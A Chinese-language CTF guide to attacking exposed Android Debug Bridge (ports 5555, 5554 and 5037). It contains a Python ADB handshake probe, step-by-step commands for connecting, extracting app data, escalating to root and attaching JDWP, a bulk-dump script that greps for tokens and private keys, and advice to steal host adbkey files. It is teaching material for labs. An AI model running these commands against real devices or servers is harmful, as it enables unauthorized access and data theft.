---
title: "CTF Mobile - ADB 暴露与调试接口攻击"
categories: ["mobile"]
topics:
  - "ADB 协议握手与端口指纹"
  - "adbd 鉴权模型与授权状态"
  - "TCP 5555 暴露与无线调试"
  - "adb shell 能力边界与提权条件"
  - "logcat/dumpsys 信息泄露面"
  - "模拟器 console 端口与云手机差异"
signals:
  - "nmap 显示 5555/tcp open 且无 HTTP/TLS 响应"
  - "5553、5554、5555 连续端口同时开放"
  - "socket 发送 CNXN 后回包含 'device::ro.product.name='"
  - "adb devices 显示 'device' 而非 'unauthorized'"
  - "adb shell getprop service.adb.tcp.port 返回 5555"
  - "adb shell id 输出 uid=2000(shell) gid=2000(shell)"
  - "logcat 中出现 AdbDebuggingManager 或 adbd 关键字"
load_when: "目标开放 5555/5554 端口、需要判断 ADB 是否未授权、或拿到 adb shell 后要规划取数路径时加载本文"
---

# CTF Mobile - ADB 暴露与调试接口攻击

> **适用版本**：Android 4.4–15（API 19–35）；`adb` 鉴权自 4.2.2 引入 RSA 密钥，无线调试配对自 Android 11（API 30）引入 TLS，`adb backup` 自 Android 12 弃用
> **最后更新**：2026-12-13
> **覆盖**：ADB 协议与 CNXN 指纹、adbd 鉴权与授权状态、5555 暴露与无线调试、shell 权限边界、logcat/dumpsys 泄露面、模拟器 console
> **参考**：Android Developers adb 文档、AOSP adb 源码仓库、OWASP MASTG、Android 11 无线调试公告

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ADB 暴露的判读只有三个问题：端口是不是 adbd、adbd 要不要鉴权、shell 能做到哪一步。第一问靠协议指纹（不是 banner，adbd 不主动说话）；第二问靠 `adb devices` 的状态列；第三问看 `id` 与 `getprop ro.debuggable`。三问都有确定答案后再谈取数，否则会在 `unauthorized` 上浪费大量时间。

判据（看到 X 说明 Y）：

- 5555/tcp 可连接但连上后服务端一个字节都不发，说明极可能是 adbd——它必须等客户端先发 `CNXN`，HTTP 服务不会这样。
- 发送合法 `CNXN` 包后收到 `AUTH` 或 `CNXN` 回包且 payload 以 `device::` 开头，说明协议层已确认是 adbd，payload 里直接带机型与版本。
- `adb devices` 状态为 `device`，说明设备侧已存在该主机公钥（`/data/misc/adb/adb_keys`），无需再点授权弹窗。
- 状态为 `unauthorized`，说明连接成功但对方未接受公钥，需要设备端点「允许 USB 调试」，远程场景基本无解，除非能物理接触或已有其他写入口。
- 状态为 `offline`，说明 adbd 进程在但 USB/TCP 层异常（常见于 adbd 重启中途、或 TCP 连接被中间设备半关）。
- `adb shell getprop service.adb.tcp.port` 返回 `5555`，说明 `setprop service.adb.tcp.port 5555` + `stop adbd/start adbd` 被人为开过，端口是持久的还是临时的要看 `persist.adb.tcp.port`。
- `adb shell getprop ro.debuggable` 返回 `1` 且 `ro.secure` 为 `0`，说明是 userdebug/eng 镜像，`adb root` 大概率直接成功，整个 `/data` 可读。
- `adb shell id` 输出 `uid=2000(shell)`，说明只是 shell 用户，私有目录仍需 run-as/debuggable 或 root，不要指望 `cat /data/data/*`。
- 5554/tcp 开放且 5555 也开放，说明这是模拟器（console 5554 + adbd 5555 的固定配对），可用 console 的 `auth` 或直接 `adb root`。
- `adb shell settings get global adb_enabled` 返回 `1`，说明开发者选项里的 USB 调试开关是开的，配合 `service.adb.tcp.port` 才构成网络暴露。
- logcat 里出现 `AdbDebuggingManager: ...` 或 `adbd` 的 `stray` 关键字，说明有调试连接行为被记录，可作为「谁连过」的证据。

决策（看到 X → 下一步）：

| 观察 | 下一步 |
| --- | --- |
| 5555 可连、无 banner | 发 CNXN 探针确认，再 `adb connect` 看状态 |
| `adb connect` 返回 `connected` 但 `devices` 是 `unauthorized` | 找设备端授权旁路（模拟器 console / 已有 root / 物理按键） |
| `devices` 直接是 `device` | 立刻 `adb shell id` + `getprop ro.debuggable` 定权限层级 |
| `ro.debuggable=1` | `adb root` 后重连，直接 `tar` 整个 `/data` |
| shell uid 且无 root | 转 debuggable 判定与 run-as（见备份篇），或找 exported provider |
| 5554 开放 | 试模拟器 console `auth`，或 `adb -s emulator-5554 root` |
| 只有 5037 | 那是**本地** adb server 端口，不是设备暴露，别打错目标 |

按序补测清单（命中即止）：

1. `nmap -Pn -p 5554,5555,5556,5037,8080 <ip>` —— 先定端口集合，注意 5037 是本机 server 不是设备。
2. 原始 socket 发 CNXN 探针 —— 区分 adbd 与「占着 5555 的其它服务」，这是最硬的判据。
3. `adb connect <ip>:5555 && adb devices -l` —— 看状态列与 `device`/`unauthorized`。
4. `adb shell id; adb shell getprop ro.debuggable; adb shell getprop ro.secure` —— 三条属性定权限上限。
5. `adb shell pm list packages -3` —— 包清单，定位目标应用。
6. `adb shell dumpsys package <pkg> | grep -E 'DEBUGGABLE|dataDir'` —— 决定走 run-as 还是走数据提取。
7. `adb logcat -b all -d | grep -iE 'flag|token|pass'` —— 低成本高回报，先扫一遍再谈逆向。

## 核心知识点

### ADB 协议与 CNXN 握手

- ADB 是二进制消息协议，设备侧由 `adbd` 实现，主机侧是 `adb server`；两端都用同一个 24 字节消息头。
- 消息头字段（小端）：`command`（4B ASCII）、`arg0`（4B）、`arg1`（4B）、`data_length`（4B）、`data_crc32`（4B）、`magic`（4B，等于 `command ^ 0xFFFFFFFF`）。
- 常用 command：`CNXN`（0x4e584e43，建连）、`AUTH`（0x48545541，鉴权）、`OPEN`（0x4e45504f，开流）、`OKAY`（0x59414b4f）、`WRTE`（0x45545257）、`CLSE`（0x45534c43）。
- 建连流程：客户端发 `CNXN`（版本 `0x01000000`，maxdata 常见 `256*1024`，payload 形如 `host::\x00`），设备回 `CNXN` 或 `AUTH`。
- `CNXN` 的 payload 是 `banner`，格式 `device::<serial>?<props>`，典型值 `device::ro.product.name=xxx;ro.product.model=yyy;ro.product.device=zzz;`。
- `AUTH` 的 `arg0` 是类型：`1`=`TOKEN`（设备发 20 字节随机 token 要求签名）、`2`=`SIGNATURE`（主机回 RSA 签名）、`3`=`RSAPUBLICKEY`（主机回公钥）。
- 签名用 RSA-2048 + PKCS#1 v1.5，对 token 做 SHA-1 后签名；设备用 `adb_keys` 里的公钥验签。
- 鉴权成功后设备发 `CNXN`，之后所有流都用 `OPEN`/`OKAY`/`WRTE`/`CLSE` 走多路复用（local-id 与 remote-id 配对）。
- 探针只需发 `CNXN` 并读 24 字节头：回 `AUTH` 说明需要鉴权，回 `CNXN` 说明已信任（老的无鉴权 adbd 直接给 `CNXN`）。
- `data_crc32` 在部分实现里被忽略，但构造探针时仍应填对，否则某些版本直接断链。
- 该协议无加密，明文可见 banner 与后续 shell 输出；无线调试（Android 11+）是另一套 TLS 包封，不共用这个明文握手。

```python
import socket, struct, zlib
ADB_CNXN, ADB_AUTH = 0x4e584e43, 0x48545541
def probe(host, port=5555, timeout=3):
    payload = b"host::\x00"
    hdr = struct.pack("<6I", ADB_CNXN, 0x01000000, 256 * 1024,
                      len(payload), zlib.crc32(payload) & 0xffffffff,
                      ADB_CNXN ^ 0xffffffff)
    s = socket.create_connection((host, port), timeout); s.sendall(hdr + payload)
    head = s.recv(24)
    if len(head) < 24: return "not-adb"
    cmd, a0, a1, ln, crc, magic = struct.unpack("<6I", head)
    body = s.recv(ln).decode("utf-8", "replace") if ln else ""
    return {ADB_CNXN: "adb-trusted", ADB_AUTH: "adb-auth-required"}.get(cmd, hex(cmd)), body[:200]
print(probe("192.168.1.10"))
```

### adbd 鉴权模型与授权状态

- Android 4.2.2 起 adbd 要求 RSA 鉴权，主机密钥默认在 `~/.android/adbkey`（私钥）与 `~/.android/adbkey.pub`。
- 设备侧信任列表是 `/data/misc/adb/adb_keys`，一行一个 base64 公钥；`ro.adb.secure=1` 时强制校验，`=0` 时跳过。
- 首次连接时设备弹「允许 USB 调试吗」对话框，勾选「一律允许」才会写入 `adb_keys`；这是 `unauthorized` 的唯一正常解。
- `adb kill-server` 后重连会复用 `~/.android/adbkey`，因此「换一台主机连同一设备」必然重新弹窗——这也说明公钥是主机维度而非设备维度。
- 状态机：`offline`（TCP 通但协议未完成）→ `unauthorized`（AUTH 未通过）→ `device`（CNXN 成功）；`no permissions` 是 Linux udev 规则问题，只出现在 USB 场景。
- 无线调试（Android 11+）：`adb pair <ip>:<pair_port>` 用 6 位配对码走 TLS-PSK，配对成功后 `adb connect <ip>:<connect_port>`，两个端口不同且 connect 端口每次重启会变。
- 配对信息落在 `/data/misc/adb/adb_keys` 与 `~/.android/adbkey`，配对端口由 mDNS 服务 `_adb-tls-pairing._tcp` 广播，可用 `adb mdns services` 发现。
- 模拟器镜像通常是 `ro.adb.secure=0`，`adb connect` 即 `device`，这也是「云手机/模拟器常被当靶场」的原因。
- `adb root` 只在 `ro.debuggable=1` 的 userdebug/eng 构建生效，执行后 adbd 以 root 重启；`ro.secure=1` 的 user 版返回 `adbd cannot run as root in production builds`。
- `adb unroot` 回退；`adb remount` 需要 `adb root` + verity 关闭（`adb disable-verity` 后重启）。

### TCP 暴露与 5555 端口

- adbd 默认只监听 USB（unix socket），要开 TCP 必须 `setprop service.adb.tcp.port 5555` 再重启 adbd，或 `adb tcpip 5555`（要求当前已有 USB 连接）。
- `persist.adb.tcp.port=5555` 会让每次开机都开 TCP，是「设备出厂就带 5555」的常见根因；单查 `service.adb.tcp.port` 只能看到当前会话值。
- `stop adbd; start adbd` 是属性生效的标准做法；`setprop ctl.restart adbd` 在部分版本可用。
- TCP 模式下没有 USB 的物理隔离，任何能路由到该 IP 的主机都可尝试连接，鉴权成为唯一防线。
- 5555 是约定俗成的默认值，不是协议强制；改端口后用 `adb connect ip:port` 照样可用，扫描时别只盯 5555。
- 模拟器固定占用 5554（console）与 5555（第一个实例的 adbd），多开实例依次 5556/5557、5558/5559。
- 5037 是本机 `adb server` 的监听端口，暴露在公网等于把「本机所有已连接设备」的控制权交出去，危害比 5555 更大但少有人扫。
- `adb -a nodaemon server` 会让 server 监听所有网卡；默认只绑 `127.0.0.1`，是否暴露看 `netstat -ano | findstr 5037` 的绑定地址。
- 端口暴露的判据不能只看 open：adbd 在 `unauthorized` 状态下仍接受 TCP 连接并回 `AUTH`，所以「能连上」不等于「能用」。
- 云手机/真机农场的 5555 常被 NAT 到公网并已授权，属于「连上即 `device`」的高价值目标。

### adb shell 的能力与边界

- `adb shell` 落地用户是 `shell`（uid 2000，gid 2000），属于 `shell` 组，附加组通常含 `inet`、`net_bt`、`readproc`、`sdcard_rw`（版本相关）。
- 可读：`/sdcard`、`/storage/emulated/0`、`/data/local/tmp`（可写可执行）、`/proc`（部分）、`logcat`（多数版本允许）。
- 不可读：`/data/data/<pkg>`、`/data/system`、`/data/misc`；除非目标包 `debuggable=true` 走 `run-as`，或设备已 root。
- `pm` 子命令：`pm list packages [-3] [-f]`、`pm path <pkg>`、`pm dump <pkg>`、`pm grant/revoke`、`pm clear`、`pm install/uninstall`（install 需要 `/data/local/tmp` 有可读 APK）。
- `am` 子命令：`am start [-n component] [-d uri] [-a action] [-e key value]`、`am broadcast`、`am force-stop`、`am set-debug-app`、`am stack list`。
- `content` 子命令：`content query --uri <uri> [--projection] [--where] [--sort]`、`content insert`、`content call`，是免写代码读 provider 的捷径。
- `dumpsys` 是信息密度最高的入口：`dumpsys activity`（栈与 Intent）、`dumpsys package`（权限与 flags）、`dumpsys window`（当前焦点）、`dumpsys meminfo`（进程）、`dumpsys batterystats`（历史活动）。
- `screencap -p > /sdcard/s.png` 与 `input tap/swipe/text` 可在无 UI 交互能力时驱动应用；`input text` 不支持中文，需走 `am broadcast` 或 ADBKeyboard。
- `settings get/put global|secure|system <key>` 可读写部分系统配置（如 `adb_enabled`、`development_settings_enabled`），`put` 对 `secure` 表需要相应权限。
- `adb install -g` 可一次性授予全部运行时权限，`-t` 允许 testOnly 包，`--user 10` 指定用户，是复现环境的标准姿势。
- `adb exec-out` 不做 pty 换行转换，取二进制文件必须用它；`adb shell cat` 会把 `\n` 变 `\r\n` 破坏 SQLite 与图片。

### logcat / dumpsys 信息泄露面

- `logcat -b all -d` 一次 dump 所有缓冲区（main/system/crash/events），比默认 `main` 多出系统与崩溃日志。
- 应用常把 token、URL、SQL 语句打进 `Log.d`；`logcat -d | grep -iE 'token|pass|flag|http'` 是成本最低的突破口。
- `dumpsys activity intents` 列历史 Intent（含 extra 与 data URI），能直接看到 deeplink 传参与授权 URI。
- `dumpsys activity recents` 列最近任务，`dumpsys activity top` 给当前 Activity 的 View 树与 Intent，`dumpsys window` 给焦点窗口。
- `dumpsys package <pkg>` 含 `flags=[ DEBUGGABLE ... ]`、`dataDir`、`userId`、`grantedPermissions`，是判权限面的权威来源。
- `dumpsys meminfo <pkg>` 给内存分布，配合 `procrank` 可定位大对象；堆 dump 需要 debuggable 或 root。
- `dropbox`（`/data/system/dropbox`）含崩溃与 ANR 记录，shell 通常不可读，需 root 或 `dumpsys dropbox --print`。
- `bugreport` 是打包全量日志与 dumpsys，`adb bugreport out.zip` 在 shell 权限下即可产出，是「一次性拿全」的重武器。
- 日志缓冲区有环形上限（`logcat -g` 查看），高频率应用会挤掉早期记录，取证要趁早。
- `logcat -c` 清空是常见反制，检测到调试连接后应用可能主动清 log；先 `bugreport` 备份再操作。

### 模拟器 console 与 qemu 差异

- 模拟器 console 端口固定为 `5554 + 2n`，adbd 为 `5555 + 2n`；console 走 telnet 风格文本协议，不是 ADB 二进制协议。
- 首次连 console 需 `auth <token>`，token 在主机 `~/.emulator_console_auth_token`，无 token 时只能执行 `help`。
- console 命令：`avd name`、`network status`、`sms send`、`geo fix`、`kill`、`redir add tcp:<host>:<guest>`，`redir` 可把 guest 端口映射到 host。
- `adb -s emulator-5554 root` 在 AOSP 镜像上直接生效（`ro.debuggable=1`），Google Play 镜像则拒绝。
- 模拟器的 `goldfish`/`ranchu` 内核与真机差异明显：`/proc/cpuinfo` 有 `goldfish`、`ro.hardware=goldfish|ranchu`、`ro.kernel.qemu=1`，是模拟器检测的经典判据（检测对抗另见模拟器检测篇）。
- 云手机本质是容器化的 Android 实例，常保留 5555 且不弹授权框，`adb connect` 即 `device`，但 `/data` 往往被裁剪。
- Genymotion 用 VirtualBox，adbd 端口可能不是 5555；Waydroid 走容器，`adb connect <ip>:5555` 常见。
- 模拟器的 `adb shell` 用户仍是 shell，但 `adb root` 后等于真 root，这是模拟器靶场与真机靶场的最大差别。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/协议层（ADB 消息格式与鉴权模型是否仍成立）｜L2 实现/库层（adbd、platform-tools、`adb pair` 的版本行为）｜L3 工具/环境层（5555 暴露形态、模拟器 console、云手机、MDM）｜L4 题型/出题层（"开放 5555 的容器"还是"给一个已授权 shell"）；L1 基本不动，L3 随平台策略与部署方式整体漂移。
- **L1｜ADB 二进制协议（CNXN/AUTH/OPEN/WRTE）**：仍然成立。24 字节头、`magic = command ^ 0xFFFFFFFF`、`AUTH` 的 TOKEN/SIGNATURE/RSAPUBLICKEY 三型在 platform-tools 35/36（2024–2025）仍是这套，本文的 CNXN 探针无需改动；真正分叉的是无线调试另走 TLS 通道，明文 5555 与 `adb pair` 是两条独立路径。
- **L1｜RSA 鉴权与 `adb_keys` 白名单**：仍然成立。Android 4.2.2 起的 `~/.android/adbkey` 主机私钥加设备 `/data/misc/adb/adb_keys` 信任列表机制，到 Android 16（API 36）未变；`unauthorized` 仍然只能靠设备端授权或已信任主机的私钥解决，远程无解这一点不会因为系统版本升级而松动。
- **L2｜`adb pair` 与无线调试（Android 11+）**：条件可用。API 30 起用 6 位配对码走 TLS-PSK，配对端口与 connect 端口分离且 connect 端口每次重启会变，mDNS 用 `_adb-tls-pairing._tcp` 广播；Android 14/15 上必须用 `adb mdns services` 现查端口，脚本硬编码端口必然失败。
- **L2｜`adb backup` 作为取数路径**：已失效。Android 12（API 31，2021-10）把它标为弃用，targetSdk 31+ 的包在 Android 14/15/16 真机上常"正常退出但 0 字节"；本文 Step 4 的三条并行路线里，`bugreport` + `content query` + `run-as` 才是当前主线，不要再把备份当首选。
- **L2｜`adb shell` 的 uid 2000 边界**：仍然成立。shell 用户与附加组在 Android 16 上仍读不到 `/data/data/<pkg>`，`run-as`/root 仍是唯一正路；`adb root` 只对 `ro.debuggable=1` 的 userdebug/eng 镜像生效，生产版报 `adbd cannot run as root in production builds` 的文案多年未变。
- **L3｜`adb exec-out` 与 pty 换行**：仍然成立。platform-tools 35/36 上 `adb shell cat` 仍会把 `\n` 转成 `\r\n`，取 SQLite、图片、加固 so 必须用 `adb exec-out`；这是本文 Step 4 里最不随版本变化、也最容易踩坏产物的一条。
- **L3｜`logcat -b all -d` 与 `dumpsys activity intents`**：条件可用。Android 12 起系统对部分 buffer 与 intents 历史做了裁剪，非 root 下 `events`/`crash` 可能不全；判据仍是 grep 命中敏感串，拿不到就退回 `adb bugreport` 全量包，别在单条 logcat 上反复重试。
- **L3｜模拟器 console 5554 与 qemu 指纹**：仍然成立。AOSP/Google Play 镜像到 Android 16 仍按 console 5554、adbd 5555 的固定配对，`ro.hardware=ranchu`、`ro.kernel.qemu=1` 与 `/proc/cpuinfo` 的 `goldfish` 仍是经典判据；云手机多实例共享同一段端口的行为也没有改变。
- **L3｜5037 端口暴露**：窗口收窄。5037 始终是本机 adb server 端口，platform-tools 默认只绑 `127.0.0.1`，只有 `adb -a nodaemon server` 才对外；这类暴露在 2023 年后的公网目标里已少见，但"扫到 5037 就以为设备暴露"仍是高频误判。
- **L4｜题型**：仍然成立。2023–2026 的 mobile 题里"给一个开放 5555 的容器让你 adb 进去"仍是主流入口，难度重心已从"连上"转到"shell 权限内取数"；只看到端口 open 就下结论仍是最常见的失分点。
- **验证**：`adb connect <ip>:5555 && adb devices -l` 显示 `device` 后，`adb shell id` 输出 `uid=2000(shell)`、`adb shell getprop ro.debuggable` 与 `adb root` 的结果一致，才算本文主路径在当前镜像成立；状态为 `unauthorized` 时直接判死，不必继续试 `-s` 与重连。

## 攻击链与解题流程

### Step 1 端口发现与协议指纹

**目的**：确认 5555 上跑的确实是 adbd，而不是恰好占用同端口的其它服务，避免后续所有命令都在打空气。

**命令**：

```bash
nmap -Pn -p 5037,5554,5555,5556,5585 <target>
python3 adb_probe.py <target> 5555
adb connect <target>:5555 && adb devices -l
```

**失败分支**：CNXN 探针无回包 → 不是 adbd，改扫 5554 与高位端口；回包 command 是未知值 → 记录十六进制值去比对其它协议（如 MQTT/自定义 RPC）；`adb connect` 卡住 → 目标有防火墙半开，用 `nc -zv` 与探针双重确认后放弃该端口。

### Step 2 判定鉴权状态与可用性

**目的**：区分「能连」与「能用」，把 `unauthorized` 与 `device` 分开处理。

**命令**：

```bash
adb devices -l
adb -s <target>:5555 shell id
adb -s <target>:5555 shell getprop ro.debuggable
adb -s <target>:5555 shell getprop service.adb.tcp.port
```

**失败分支**：状态 `unauthorized` → 查是否有模拟器 console 可 `auth`、是否有前置 shell/应用写权限能改 `adb_keys`、是否设备端可物理确认；状态 `offline` → `adb disconnect` 后重连，仍失败则判定 TCP 层被中间设备干扰；`error: device not found` → 确认 `adb kill-server` 后重新 `connect`，多设备时务必带 `-s`。

### Step 3 枚举包、权限与调试状态

**目的**：找到目标应用并判断它的 debuggable 状态，决定 Step 4 走 run-as 还是走内容层。

**命令**：

```bash
adb shell pm list packages -3
adb shell dumpsys package com.target.app | grep -E 'versionName|dataDir|userId|DEBUGGABLE'
adb shell dumpsys activity intents | grep -i 'content://' | head
```

**失败分支**：`pm list packages` 被策略拦截（企业设备）→ 改读 `dumpsys activity recents` 与 `logcat` 里的包名；`dumpsys package` 输出被裁剪 → 用 `cmd package dump <pkg>` 或 `pm dump`；目标包不存在 → 确认是否多用户（`pm list users` + `--user`）。

### Step 4 提取数据（三条并行路线）

**目的**：在 shell 权限边界内尽可能多拿数据，三条路线按成功率排序尝试。

**命令**：

```bash
# 路线 A：debuggable -> run-as
adb exec-out run-as com.target.app tar -c databases shared_prefs files | tar -x -C ./dump
# 路线 B：内容层 -> provider 直读
adb shell content query --uri content://com.target.app.items --projection "*" > items.txt
# 路线 C：日志与状态
adb logcat -b all -d > all.log; adb shell dumpsys activity intents > intents.txt
adb bugreport ./bugreport.zip
```

**失败分支**：run-as 报 `not debuggable` → 走 B/C；provider 报 `Permission Denial` → 试 `content call` 或找 exported 组件；`bugreport` 超时 → `adb shell dumpsys > dumpsys.txt` 分批取；全部失败 → 走 Step 5 的提权或改打应用自身漏洞。

### Step 5 提权或换面

**目的**：在数据拿不全时提升权限层级，或把攻击面从「设备接口」转回「应用逻辑」。

**命令**：

```bash
adb root && adb wait-for-device && adb remount
adb shell su -c 'tar -c /data/data/com.target.app' | tar -x -C ./root_dump
adb forward tcp:8700 jdwp:$(adb shell pidof com.target.app) && jdb -attach localhost:8700
```

**失败分支**：`adbd cannot run as root in production builds` → 无 root 面，转 JDWP/run-as/Frida；`su` 不存在 → 检查 Magisk 的 `su` 是否被 hide，`adb shell which su` 与 `ls /sbin/su` 双查；`adb root` 后设备掉线 → `adb kill-server` 重来，或等待 `wait-for-device`；以上都断 → 明确记录「此目标仅 shell 层可用」，转应用层漏洞。

## 常见变体与绕过

- **5555 无鉴权**：`ro.adb.secure=0` 的老设备或模拟器，`adb connect` 直接 `device`；判据是 `adb devices` 状态列无 `unauthorized` 过渡。
- **已授权白名单**：设备只接受特定主机公钥；判据是换主机后立刻 `unauthorized`，原主机仍 `device`，需窃取 `~/.android/adbkey`。
- **随机端口**：改 `service.adb.tcp.port` 到非 5555；判据是全端口扫描在非常高位的端口上出现 CNXN 回包。
- **持久化 TCP 端口**：`persist.adb.tcp.port` 让重启后仍开；判据是重启设备后端口依旧 open。
- **无线调试配对被禁用**：Android 11+ 关闭「无线调试」开关，仅留 `adb tcpip` 的 legacy 路径；判据是 `adb pair` 连接被拒而 `adb connect` 仍可用。
- **mDNS 隐藏**：关掉 `_adb-tls-connect._tcp` 广播；判据是 `adb mdns services` 为空但已知端口仍可 connect。
- **5037 暴露**：本机 adb server 绑到 `0.0.0.0`；判据是远程 `adb -H <ip> devices` 能列出对方已连设备，危害是串到别人设备。
- **模拟器 console 未加 token**：`~/.emulator_console_auth_token` 为空；判据是 `telnet ip 5554` 后直接 `avd name` 成功。
- **云手机的共享 adbd**：一台物理机多实例共享 5555 段；判据是同一 IP 的相邻端口序列都能 connect 且 banner 里 `ro.serialno` 不同。
- **企业 MDM 限制**：`adb_enabled=0` 或 device owner 禁用调试；判据是 `settings get global adb_enabled` 返回 `0`，此时端口可能仍 open 但拒绝 CNXN。
- **鉴权弹窗被自动化点掉**：某些靶场脚本自动 `pm grant` 授权，导致 `device` 状态来得异常快；判据是 `dumpsys adb` 里授权时间戳早于连接时间。

## 工具与脚本模板

- `adb connect <ip>:5555`：TCP 连接入口，成功后 `adb devices -l` 看状态列。
- `adb -s <serial> shell <cmd>`：多设备时必须带 `-s`，否则命令落到默认设备。
- `adb exec-out <cmd>`：不做 pty 转换，取二进制/大文件唯一正确姿势。
- `adb root` / `adb unroot`：userdebug 上重启 adbd 为 root；生产版直接报错。
- `adb tcpip 5555`：USB 在线时切 TCP 监听，等价于 `setprop service.adb.tcp.port 5555` + 重启 adbd。
- `adb pair <ip>:<port>`：Android 11+ 无线调试配对，需 6 位配对码，走 TLS。
- `adb mdns services`：列 mDNS 广播的 `_adb-tls-pairing._tcp`/`_adb-tls-connect._tcp`，用于发现随机端口。
- `adb shell pm list packages -3 -f`：第三方包与 APK 路径，定位目标。
- `adb shell dumpsys package <pkg>`：权限、flags、dataDir、userId 的权威来源。
- `adb shell content query --uri <uri> --projection "*"`：免写代码读 provider。
- `adb shell logcat -b all -d`：全缓冲区日志，先于逆向扫敏感串。
- `adb shell bugreport`：全量日志+dumpsys 打包，一次性取证。
- `adb shell screencap -p /sdcard/s.png` + `adb pull`：无 UI 能力时确认应用状态。
- `adb shell input tap X Y` / `input text 'abc'`：脚本化点击与输入，`input text` 不支持中文。
- `nmap -Pn -p 5554,5555,5556,5037` 与自写 CNXN 探针：暴露面扫描与协议确认。

```bash
# 拿到一个可用 adb 后的一键取证（shell 权限下尽量多拿）
T="<target>:5555"; O=./adb_dump; mkdir -p "$O"
adb -s "$T" shell 'getprop' > "$O/props.txt"
adb -s "$T" shell 'pm list packages -3' > "$O/pkgs.txt"
adb -s "$T" shell 'dumpsys activity intents' > "$O/intents.txt"
adb -s "$T" shell 'dumpsys package' > "$O/packages.txt"
adb -s "$T" logcat -b all -d > "$O/all.log"
adb -s "$T" shell 'ls -l /data/local/tmp /sdcard' > "$O/dirs.txt"
adb -s "$T" pull /sdcard "$O/sdcard" 2>/dev/null
grep -riE 'flag\{|token=|BEGIN (RSA|EC) PRIVATE' "$O" | head -30
```

依赖：`adb`（platform-tools）、`nmap`、可选 `python3` 跑 CNXN 探针。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `adb connect` 成功但命令全报 `unauthorized` | 设备未接受主机公钥 | 设备端点允许；远程场景改走 console/已授权主机 |
| 端口 open 但 `adb connect` 超时 | 不是 adbd，或中间设备丢包 | 先发 CNXN 探针确认协议，再决定是否继续 |
| `adb devices` 显示 `offline` | adbd 重启中或 TCP 半开 | `adb disconnect` 后重连，仍失败换端口/换网络路径 |
| `adb root` 报 `cannot run as root in production builds` | `ro.secure=1` 的 user 构建 | 放弃 root，转 run-as / provider / 应用漏洞 |
| `cat /data/data/<pkg>/x` 报 `Permission denied` | shell uid 2000 无权读私有目录 | 确认 debuggable 用 `run-as`，或先 `adb root` |
| `exec-out` 前用了 `shell`，取回的 db 打不开 | pty 把 `\n` 转成 `\r\n` 破坏页结构 | 一律 `adb exec-out`，或用 `stty raw` |
| `pm list packages` 看不到目标应用 | 多用户/工作资料 | `pm list users` 后加 `--user 10` |
| `content query` 报 `Permission Denial` | provider 需要权限或未 exported | 换 exported 组件，或走应用内 Frida 调用 |
| 5037 被扫到就以为设备暴露 | 5037 是主机 adb server，不是设备 adbd | 确认绑定地址，攻击面是「对方主机上的所有设备」 |
| `input text` 中文变问号 | InputManager 不支持非 ASCII | 用 ADBKeyboard 或 `am broadcast` 传参 |

验证：CNXN 探针收到 `AUTH` 或 `CNXN` 回包，才判定端口是 adbd，仅「端口 open」不算。
验证：`adb devices -l` 状态列为 `device` 且 `adb shell id` 有输出，才算真正可用，`connect` 成功但命令报错不算。
验证：`getprop ro.debuggable` 与 `adb root` 的结果一致（1 且 root 成功），才能断定有 root 面。
验证：`adb exec-out cat` 取回文件的 md5 与设备侧 `md5sum` 一致，才算传输无损。
验证：`dumpsys package <pkg>` 里出现 `DEBUGGABLE` 后 run-as 成功，才算 debuggable 路线闭环。

## 进阶方向

- ADB over TLS（Android 11+ 无线调试）的握手包结构：抓 `adb pair` 的流量，比对配对码如何派生 PSK，验证能否离线重放。
- `adb server` 的 5037 暴露面：在本机绑定 `0.0.0.0` 后用远程 `adb -H` 接管，测量可枚举到的设备与权限范围。
- CNXN banner 的字段稳定性：在真机、模拟器、云手机上各抓一次，列出 `ro.product.*` 的差异，做成指纹库。
- `adb root` 的判定链：在 `ro.debuggable=0` 但 `ro.secure=0` 的镜像上实测，确认到底哪个属性卡住，避免误判。
- `adb backup` 弃用后的替代取证链（Android 12+）：比对 `bugreport`、`content query`、JDWP 三条路的数据完整度。
- 多实例云手机共享 adbd 的边界：同一 IP 连续端口的 banner 差异能否映射到不同租户，验证是否存在跨租户读取。
- 鉴权弹窗的自动化点击：验证 `settings put secure` 或 Accessibility 自动化能否在无人值守下把 `unauthorized` 变 `device`（仅在自己的靶机上做）。

## 参考来源

- Android Developers — Android Debug Bridge (adb)（connect/tcpip/root/pair 命令）：https://developer.android.com/tools/adb （访问于 2026-12-13）
- Android Developers — Run apps on a hardware device（无线调试与配对流程）：https://developer.android.com/studio/run/device （访问于 2026-12-13）
- Android 开源项目 — adb 源码仓库（协议结构与 adbd 鉴权实现）：https://android.googlesource.com/platform/packages/modules/adb/ （访问于 2026-12-13）
- OWASP Mobile Application Security Testing Guide：https://mas.owasp.org/MASTG/ （访问于 2026-12-13）
- Android Developers — Android 11 行为变更（无线调试与配对）：https://developer.android.com/about/versions/11/behavior-changes-11 （访问于 2026-12-13）
- Android Developers — logcat 命令行工具（`-b all` 缓冲区选择与 `-d` 一次性 dump）：https://developer.android.com/studio/command-line/logcat （访问于 2026-12-13）
- Frida 官方文档（adb 环境下的注入与附加）：https://frida.re/docs/android/ （访问于 2026-12-13）
